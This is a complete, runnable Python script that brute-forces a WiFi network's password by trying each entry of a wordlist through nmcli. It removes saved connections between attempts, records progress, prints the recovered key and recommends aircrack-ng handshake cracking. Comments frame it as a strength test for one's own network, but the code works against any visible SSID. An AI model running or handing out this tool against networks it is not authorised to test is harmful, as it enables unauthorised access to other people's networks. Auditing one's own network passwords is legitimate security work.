#!/usr/bin/env python3
"""
wifi_bruteforce_nmcli.py — Try a wordlist of passwords against a WiFi network via nmcli
⚠️ For use ONLY on your own network and for ethical penetration testing
"""

import subprocess
import sys
import os
import time
import string

def is_valid_psk(password):
    """
    Check if password meets NetworkManager PSK format requirements.
    - ASCII passphrase: length 8 to 63
    - Hex key: length 64, containing only 0-9/a-f/A-F
    """
    pw_len = len(password)
    if 8 <= pw_len <= 63:
        return True
    if pw_len == 64:
        hex_digits = set(string.hexdigits)  # 0-9, a-f, A-F
        return all(c in hex_digits for c in password)
    return False

def is_connected_to(ssid):
    """Check if we are actually connected to the target network"""
    try:
        r = subprocess.run(
            ["nmcli", "-t", "-f", "ACTIVE,SSID", "dev", "wifi"],
            capture_output=True, text=True, timeout=10
        )
        return f"yes:{ssid}" in r.stdout
    except Exception:
        return False

def network_exists(ssid):
    """Make sure the network exists before starting"""
    try:
        r = subprocess.run(
            ["nmcli", "-t", "-f", "SSID", "dev", "wifi", "list"],
            capture_output=True, text=True, timeout=15
        )
        return ssid in r.stdout
    except Exception:
        return False

def try_password(ssid, password, timeout=45):
    """
    Single connection attempt. Returns True/False.
    """
    cmd = ["nmcli", "device", "wifi", "connect", ssid, "password", password]
    try:
        result = subprocess.run(
            cmd, capture_output=True, text=True, timeout=timeout
        )
        return result.returncode == 0
    except subprocess.TimeoutExpired:
        return False
    except Exception:
        return False

def disconnect_current(ssid):
    """Disconnect current connection before next attempt"""
    subprocess.run(
        ["nmcli", "connection", "down", ssid],
        capture_output=True, text=True, timeout=15
    )
    # Delete saved connection to avoid conflicts
    subprocess.run(
        ["nmcli", "connection", "delete", ssid],
        capture_output=True, text=True, timeout=15
    )

def load_wordlist(path):
    """Read password list, ignoring empty lines"""
    if not os.path.exists(path):
        print(f"[-] File not found: {path}")
        sys.exit(1)
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            pw = line.rstrip("\n\r")
            if pw:
                yield pw

def main():
    print("=== WiFi Password Strength Tester via nmcli (your own network only) ===")
    
    ssid = input("Network name (SSID): ").strip()
    if not ssid:
        print("[-] SSID is empty")
        sys.exit(1)
    
    wordlist_path = input("Wordlist path: ").strip()
    if not os.path.exists(wordlist_path):
        print(f"[-] File not found: {wordlist_path}")
        sys.exit(1)
    
    # Quick estimate of word count
    try:
        with open(wordlist_path, "rb") as f:
            total_lines = sum(1 for _ in f)
    except Exception:
        total_lines = -1
    
    print(f"[*] Passwords in wordlist: {total_lines if total_lines >= 0 else 'unknown'}")
    print(f"[*] Time estimate: ~6 sec/attempt -> ~{total_lines * 6 // 3600} hours (if every connection succeeds)")
    print("[!] Tip: for large lists use aircrack-ng with a handshake (thousands of times faster)")
    
    confirm = input("Continue? (y/n): ").strip().lower()
    if confirm != "y":
        print("[*] Cancelled")
        sys.exit(0)
    
    # Verify network is visible
    print(f"[*] Checking network availability: {ssid}")
    if not network_exists(ssid):
        print(f"[-] Network {ssid} is not visible. Make sure WiFi is on and it is broadcasting.")
        sys.exit(1)
    print("[+] Network found")
    
    # Disconnect any current connection to the same network
    disconnect_current(ssid)
    
    # Open progress log file
    progress_file = "wifi_bruteforce_progress.txt"
    tried = 0
    skipped = 0
    start_time = time.time()
    found_password = None
    
    try:
        for password in load_wordlist(wordlist_path):
            tried += 1
            
            # Skip passwords that don't meet PSK format requirements
            if not is_valid_psk(password):
                skipped += 1
                print(f"[{tried}/{total_lines if total_lines > 0 else '?'}] "
                      f"[!] Skipping invalid-format password (len={len(password)}): {password[:30]}...")
                continue
            
            elapsed = time.time() - start_time
            rate = tried / elapsed if elapsed > 0 else 0
            eta = (total_lines - tried) / rate if rate > 0 and total_lines > 0 else 0
            print(f"[{tried}/{total_lines if total_lines > 0 else '?'}] "
                  f"({rate:.2f} attempts/s, ETA ~{eta/60:.1f} min) Trying: {password[:30]}...")
            
            if try_password(ssid, password):
                found_password = password
                print(f"\n[+] ✅ Password found: {password}")
                print(f"[+] Total attempts: {tried} (skipped invalid: {skipped})")
                break
            else:
                # Clean up before next attempt
                disconnect_current(ssid)
                # Save progress every 50 attempts
                if tried % 50 == 0:
                    with open(progress_file, "w", encoding="utf-8") as pf:
                        pf.write(f"last_attempt={tried}\n")
                        pf.write(f"last_password={password}\n")
            
            # Small delay to avoid flooding NetworkManager
            time.sleep(1)
    
    except KeyboardInterrupt:
        print("\n[!] Stopped by user")
        print(f"[*] Tried {tried} passwords (skipped invalid: {skipped})")
    
    finally:
        if found_password:
            print(f"\n[+] Result: password is in your wordlist -> your network is weak, change it!")
            print(f"[+] Use a long passphrase (5+ random words) instead.")
            sys.exit(0)
        else:
            print(f"\n[+] Result: password not found after {tried} attempts (skipped invalid: {skipped}).")
            print("[+] This does not mean your network is fully secure — try a bigger wordlist or use aircrack-ng.")
            sys.exit(1)

if __name__ == "__main__":
    main()